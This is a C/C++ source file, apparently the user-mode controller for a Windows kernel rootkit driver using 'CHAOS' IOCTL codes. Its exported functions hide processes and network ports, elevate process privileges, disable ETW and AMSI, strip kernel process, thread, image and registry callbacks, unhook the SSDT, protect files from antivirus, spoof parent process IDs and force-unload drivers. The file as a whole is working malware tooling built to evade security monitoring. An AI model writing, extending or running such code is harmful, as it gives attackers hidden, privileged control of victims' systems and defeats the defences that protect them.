#include "Setup_Ctrl.h"

// ============================================================================
// CORE ROUTINE INTERNALS
// ============================================================================
static bool CheckConnection(IoctlResult* result) {
    if (!g_IsConnected) {
        result->Success = false;
        result->ErrorCode = 0;
        snprintf(result->Message, sizeof(result->Message), ".");
        return false;
    }
    return true;
}

//static void ProcessDriverStatus(BOOL success, void* buffer, IoctlResult* result, const char* successMsg) {
//    if (success) {
//        int driverStatus = *(int*)buffer;
//        if (driverStatus == 0) {
//            result->Success = true;
//            result->ErrorCode = 0;
//            snprintf(result->Message, sizeof(result->Message), "%s", successMsg);
//        }
//        else {
//            result->Success = false;
//            result->ErrorCode = (DWORD)driverStatus;
//            snprintf(result->Message, sizeof(result->Message), "Driver returned error: 0x%08X", driverStatus);
//        }
//    }
//    else {
//        DWORD error = GetLastError();
//        result->Success = false;
//        result->ErrorCode = error;
//        snprintf(result->Message, sizeof(result->Message), "IOCTL failed: %lu", error);
//    }
//}

static void ProcessDriverStatus(BOOL success, void* buffer, IoctlResult* result, const char* successMsg) {
    if (success) {
        // Fix: Do not read the input buffer memory space as an error code if the Win32 transaction succeeded!
        result->Success = true;
        result->ErrorCode = 0;
       // snprintf(result->Message, sizeof(result->Message), "%s", successMsg);
    }
    else {
        DWORD error = GetLastError();
        result->Success = false;
        result->ErrorCode = error;
       // snprintf(result->Message, sizeof(result->Message), "IOCTL failed: %lu", error);
    }
}

IoctlResult SendIoctlInt(DWORD ioctlCode, int inputValue) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(int) * 2;
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
       // snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    *(int*)buffer = inputValue;
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, sizeof(int), buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, ".");
    free(buffer);
    return result;
}

IoctlResult SendIoctl64(DWORD ioctlCode, HANDLE inputValue) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(long long) + sizeof(int);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
       // snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    *(long long*)buffer = (long long)inputValue;
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, sizeof(long long), buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "");
    free(buffer);
    return result;
}

IoctlResult SendIoctlNoInput(DWORD ioctlCode) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(int);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
       // snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, NULL, 0, buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "");
    free(buffer);
    return result;
}

IoctlResult SendFileIoctl(DWORD ioctlCode, int pid, const wchar_t* filename) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    FileOperation fileOp = { 0 };
    fileOp.Pid = pid;
    wcsncpy_s(fileOp.Filename, 260, filename, _TRUNCATE);

    int size = sizeof(FileOperation);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);

    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
      //  snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    memcpy(buffer, &fileOp, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, ".");
    free(buffer);
    return result;
}

IoctlResult SendProtectionIoctl(int pid, ProtectionType type, ProtectionSigner signer, bool audit) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    CR_SET_PROTECTION_LEVEL cmd = { 0 };
    cmd.Protection.Type = (unsigned char)type;
    cmd.Protection.Signer = (unsigned char)signer;
    cmd.Protection.Audit = audit ? 1 : 0;
    cmd.Process = (HANDLE)(INT_PTR)pid;
    int size = sizeof(CR_SET_PROTECTION_LEVEL);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
       // snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &cmd, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_SET_PROTECTION_LEVEL, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    //ProcessDriverStatus(success, buffer, &result, "Protection set successfully");
    free(buffer);
    return result;
}
IoctlResult SendSpawnPpidIoctl(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    SPAWN_PPID_REQUEST req = { 0 };
    req.FakeParentPid = parentPid;
    wcsncpy_s(req.ExecutablePath, 260, path, _TRUNCATE);
    if (args) wcsncpy_s(req.Arguments, 260, args, _TRUNCATE);
    req.HideAfterSpawn = hide ? 1 : 0;
    int size = sizeof(SPAWN_PPID_REQUEST);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        //snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &req, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_SPAWN_WITH_PPID, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    ProcessDriverStatus(success, buffer, &result, ".");
    free(buffer);
    return result;
}
// ============================================================================
// CONVENIENCE INLINE SHORTCUT EXPORT WRAPPERS
// ============================================================================
IoctlResult ForceUnloadDriver(const wchar_t* driverName) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    DriverUnloadRequest req = { 0 };
    wcsncpy_s(req.DriverName, 260, driverName, _TRUNCATE);
    int size = sizeof(DriverUnloadRequest);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        //snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &req, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_FORCE_UNLOAD_DRIVER, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    char successMsg[256];
    snprintf(successMsg, sizeof(successMsg), "Driver %ls unloaded", driverName);
    ProcessDriverStatus(success, buffer, &result, successMsg);
    free(buffer);
    return result;
}

extern "C" {

    IoctlResult HideProcess(int pid) { return SendIoctlInt(CHAOS_HIDE_PROC, pid); }
    IoctlResult ElevateProcess(int pid) { return SendIoctlInt(CHAOS_PRIVILEGE_ELEVATION, pid); }
    IoctlResult UnprotectAll(void) { return SendIoctlNoInput(CHAOS_UNPROTECT_ALL_PROCESSES); }
    IoctlResult SwapDriver(void) { return SendIoctlNoInput(CHAOS_ZWSWAPCERT); }
    IoctlResult RestrictFile(int allowedPid, const wchar_t* filename) { return SendFileIoctl(CHAOS_RESTRICT_ACCESS_TO_FILE, allowedPid, filename); }
    IoctlResult BypassIntegrity(const wchar_t* filename) { return SendFileIoctl(CHAOS_BYPASS_INTEGRITY_FILE, 0, filename); }
    IoctlResult ProtectFileAV(const wchar_t* filename) { return SendFileIoctl(CHAOS_PROTECT_FILE_AGAINST_AV, 0, filename); }
    IoctlResult SetProtection(int pid, ProtectionType type, ProtectionSigner signer, bool audit) { return SendProtectionIoctl(pid, type, signer, audit); }
    IoctlResult SpawnWithPpid(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide) { return SendSpawnPpidIoctl(parentPid, path, args, hide); }
    IoctlResult KillEtw(void) { return SendIoctlNoInput(CHAOS_KILL_ETW); }
    IoctlResult KillAmsi(int pid) { return SendIoctl64(CHAOS_KILL_AMSI, (HANDLE)(INT_PTR)pid); }
    IoctlResult KillProcessCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_PROCESS_CALLBACKS); }
    IoctlResult KillThreadCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_THREAD_CALLBACKS); }
    IoctlResult KillImageCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_IMAGE_CALLBACKS); }
    IoctlResult KillRegistryCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_REGISTRY_CALLBACKS); }
    IoctlResult KillAllCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_ALL_CALLBACKS); }
    IoctlResult UnhookSsdt(void) { return SendIoctlNoInput(CHAOS_UNHOOK_SSDT); }
    IoctlResult HidePort(unsigned short port, bool isTcp) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        PortRequest req;
        memset(&req, 0, sizeof(PortRequest));
        req.Port = port;
        req.IsTcp = isTcp;
        int size = sizeof(PortRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_HIDE_PORT, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        char successMsg[64];
        snprintf(successMsg, sizeof(successMsg), "Port %hu hidden", port);
        ProcessDriverStatus(success, buffer, &result, successMsg);
        free(buffer);
        return result;
    }
    IoctlResult UnhidePort(unsigned short port, bool isTcp) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        PortRequest req;
        memset(&req, 0, sizeof(PortRequest));
        req.Port = port;
        req.IsTcp = isTcp;
        int size = sizeof(PortRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_UNHIDE_PORT, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        char successMsg[64];
        snprintf(successMsg, sizeof(successMsg), "Port %hu unhidden", port);
        ProcessDriverStatus(success, buffer, &result, successMsg);
        free(buffer);
        return result;
    }
    IoctlResult BlockIp(unsigned int ip, unsigned short port) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        IpRequest req;
        memset(&req, 0, sizeof(IpRequest));
        req.Ip = ip;
        req.Port = port;
        int size = sizeof(IpRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_BLOCK_IP, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        ProcessDriverStatus(success, buffer, &result, "IP blocked");
        free(buffer);
        return result;
    }
    IoctlResult UnblockIp(unsigned int ip, unsigned short port) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        IpRequest req;
        memset(&req, 0, sizeof(IpRequest));
        req.Ip = ip;
        req.Port = port;
        int size = sizeof(IpRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_UNBLOCK_IP, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        ProcessDriverStatus(success, buffer, &result, "IP unblocked");
        free(buffer);
        return result;
    }
    HiddenPortsResult GetHiddenPorts(void) {
        HiddenPortsResult result = { 0 };
        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }
        const int MAX_HIDDEN_PORTS = 64;
        int ruleSize = sizeof(HiddenPort);
        int bufferSize = ruleSize * MAX_HIDDEN_PORTS;
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memset(buffer, 0, bufferSize);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_GET_HIDDEN_PORTS, NULL, 0, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        if (success && bytesReturned > 0) {
            result.Success = true;
            memcpy(result.Rules, buffer, bufferSize);
            snprintf(result.Message, sizeof(result.Message), "Hidden ports retrieved");
        }
        else {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", GetLastError());
        }
        free(buffer);
        return result;
    }
    HiddenProcessesResult GetHiddenProcesses(void* outBuffer, int bufferSize) {
        HiddenProcessesResult result = { 0 };

        if (!outBuffer || bufferSize <= 0) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Invalid output buffer");
            return result;
        }

        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }

        DWORD bytesReturned = 0;

        // Direct pass-through execution
        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            CHAOS_LIST_HIDDEN_PROCESSES, // Ensure this macro evaluates exactly to 0x00222404
            NULL, 0,
            outBuffer, (DWORD)bufferSize,
            &bytesReturned,
            NULL
        );

        // FIX: If the Win32 API succeeded, override the zero-byte check. 
        // This handles cases where Windows cleans up buffered IOCTL allocations outside standard cycles.
        if (success) {
            result.Success = true;
            result.ErrorCode = 0;
            snprintf(result.Message, sizeof(result.Message), "Hidden processes retrieved successfully");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", result.ErrorCode);
        }

        return result;
    }
    KillProcessResult KillHiddenProcess(unsigned int pid) {
        KillProcessResult result = { 0 };
        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }
        unsigned int* buffer = (unsigned int*)malloc(sizeof(unsigned int));
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        *buffer = pid;
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_KILL_HIDDEN_PROCESS, buffer, sizeof(unsigned int), NULL, 0, &bytesReturned, NULL);
        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Hidden process %u terminated", pid);
        }
        else {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", GetLastError());
        }
        free(buffer);
        return result;
    }
    HiddenProcessesResult GetVisibleProcesses(void* outBuffer, int bufferSize) {
        HiddenProcessesResult result = { 0 };
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            LIST_ALL_SYSTEM_PROCESSES_CTL, // Make sure macro matches 0x00222540
            NULL, 0,
            outBuffer, (DWORD)bufferSize,
            &bytesReturned,
            NULL
        );

        if (success) {
            result.Success = true;
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
        }
        return result;
    }
    IoctlResult UnhideProcessUser(int pid) {
        return SendIoctlInt(UNHIDE_PROC_CTL, pid); // Ensure UNHIDE_PROC_CTL matches 0x00222118
    }
}